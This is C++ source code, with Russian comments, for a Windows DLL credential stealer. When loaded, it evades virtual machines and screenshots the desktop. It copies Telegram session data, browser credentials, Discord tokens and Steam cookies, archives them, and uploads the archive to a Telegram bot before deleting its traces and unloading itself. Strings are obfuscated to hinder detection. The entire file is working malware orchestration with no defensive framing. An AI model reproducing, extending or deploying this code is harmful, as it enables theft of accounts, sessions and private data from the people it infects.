#include <iostream>
#include <filesystem>
#include <fstream>
#include <vector>
#include <limits>
#include <Windows.h>
#include <thread>
#include <atomic>
#include "report.h"
#include "network.h"
#include "screenshot.h"
#include "utils/utils.h"
#include "zip.h"
#include "xorstr.h"
#include "keydumper_bytes.h"
#include "messenger/telegram.h"
#include "messenger/telegram_grabber.h"
#include "messenger/discord_grabber.h"
#include "browser/browser_grabber.h"
#include "browser/standard_grabber.h"
#include "messenger/steam_grabber.h"
#include "protection/antivm.h"

namespace fs = std::filesystem;

const std::string BOT_TOKEN = xorstr("$BOT_TOKEN$");
const std::string CHAT_ID = xorstr("$CHAT_ID$");
std::string BASE_PATH;

std::atomic<bool> thread_finished = false;
HINSTANCE g_hInstance = NULL;

void unload_dll() {
    std::this_thread::sleep_for(std::chrono::milliseconds(20000));
    FreeLibrary(g_hInstance);
}

void init() {
    try {
        // 0. Anti-VM Check
        if (AntiVM::check()) {
            thread_finished = true;
            unload_dll(); // Или return, чтобы просто выйти
            return;
        }

        ReportStats::clear();

        // 1. Подготовка (это делаем в главном потоке)
        std::string username = get_username();
        std::string computer_name = get_computer_name();
        std::string system_language = get_system_language();

        std::string random_folder_name = generate_random_folder_name(12);
        std::string temp_path = get_temp_path();
        BASE_PATH = temp_path + xorstr("\\") + random_folder_name;

        // Создаем базовую директорию ДО запуска потоков
        if (!fs::exists(BASE_PATH)) {
            if (!fs::create_directory(BASE_PATH)) {
                thread_finished = true;
                return;
            }
        }

        // Вектор для хранения наших потоков
        std::vector<std::thread> threads;

        // --- ПОТОК 1: Скриншот ---
        threads.emplace_back([&]() {
            try {
                int screen_width = GetSystemMetrics(SM_CXSCREEN);
                int screen_height = GetSystemMetrics(SM_CYSCREEN);
                std::string screenshot_name = username + xorstr("@") + computer_name + xorstr("_") + system_language + xorstr(".png");
                std::string screenshot_path = BASE_PATH + xorstr("\\") + screenshot_name;
                SaveScreenshotAsPNG(screenshot_path, screen_width, screen_height);
            }
            catch (...) {}
            });

        // --- ПОТОК 2: Telegram ---
        threads.emplace_back([&]() {
            try {
                TelegramGrabber grabber;
                if (grabber.findTelegramProcesses()) {
                    grabber.copyTdata(BASE_PATH);
                }
                else {
                    grabber.findTelegramOnAllDrives();
                    grabber.copyTdata(BASE_PATH);
                }
            }
            catch (...) {}
            });

        // --- ПОТОК 3: Браузеры (Все вместе) ---
        // Запускаем их в одном потоке, чтобы они не дрались за доступ к папке Browser
        threads.emplace_back([&]() {
            try {
                // Основной граббер (через пайпы/Hollowing)
                try { BrowserGrabber::grabAll(BASE_PATH); }
                catch (...) {}

                // Стандартный граббер (Firefox и прочее)
                try { StandardBrowserGrabber::grabAll(BASE_PATH); }
                catch (...) {}
            }
            catch (...) {}
            });

        // --- ПОТОК 4: Discord (НОВОЕ) ---
        threads.emplace_back([&]() {
            try {
                DiscordGrabber::grabAll(BASE_PATH);
            }
            catch (...) {}
            });

        // --- ПОТОК 5: Steam Cookies ---
        threads.emplace_back([&]() {
            try {
                SteamGrabber::grabAll(BASE_PATH);
            }
            catch (...) {}
            });

        // --- ПОТОК 6: Сбор информации о системе и сети ---
        // Создаем отчет сразу, не дожидаясь остальных
        threads.emplace_back([&]() {
            try {
                std::string network_info_path = BASE_PATH + xorstr("\\network_info.txt");
                save_network_info(network_info_path);
            }
            catch (...) {}
            });


        // --- СИНХРОНИЗАЦИЯ (ОЖИДАНИЕ) ---
        // Главный поток ждет, пока все запущенные задачи завершатся
        for (auto& t : threads) {
            if (t.joinable()) {
                t.join();
            }
        }

        // ==========================================
        // Здесь все файлы уже собраны. Можно архивировать.
        // ==========================================

        // --- Archive ---
        std::string archive_name = username + xorstr("@") + computer_name + xorstr("_") + system_language + xorstr(".zip");
        std::string archive_path = BASE_PATH + xorstr("\\") + archive_name;

        if (!create_archive(archive_path, username)) {
            fs::remove_all(BASE_PATH);
            thread_finished = true;
            return;
        }

        // --- Report & Send ---
        // Генерируем отчет для подписи в Telegram (текст сообщения)
        std::string report = generate_compact_system_report();

        if (!send_file_to_telegram(archive_path, BOT_TOKEN, CHAT_ID, archive_name, report)) {
            // Log error
        }

        // --- Cleanup ---
        fs::remove_all(BASE_PATH);
        thread_finished = true;
        unload_dll();
    }
    catch (const std::exception& e) {
        thread_finished = true;
    }
}

FILE* m_console_stream_out{};
FILE* m_console_stream_in{};

int __stdcall DllMain(_In_ HINSTANCE instance, _In_ DWORD reason, _In_ LPVOID reserved) {
    if (reason == DLL_PROCESS_ATTACH) {
        g_hInstance = instance;
        DisableThreadLibraryCalls(instance);
        std::jthread{
            []() {
                init();
            }
        }.detach();
    }
    return 1;
}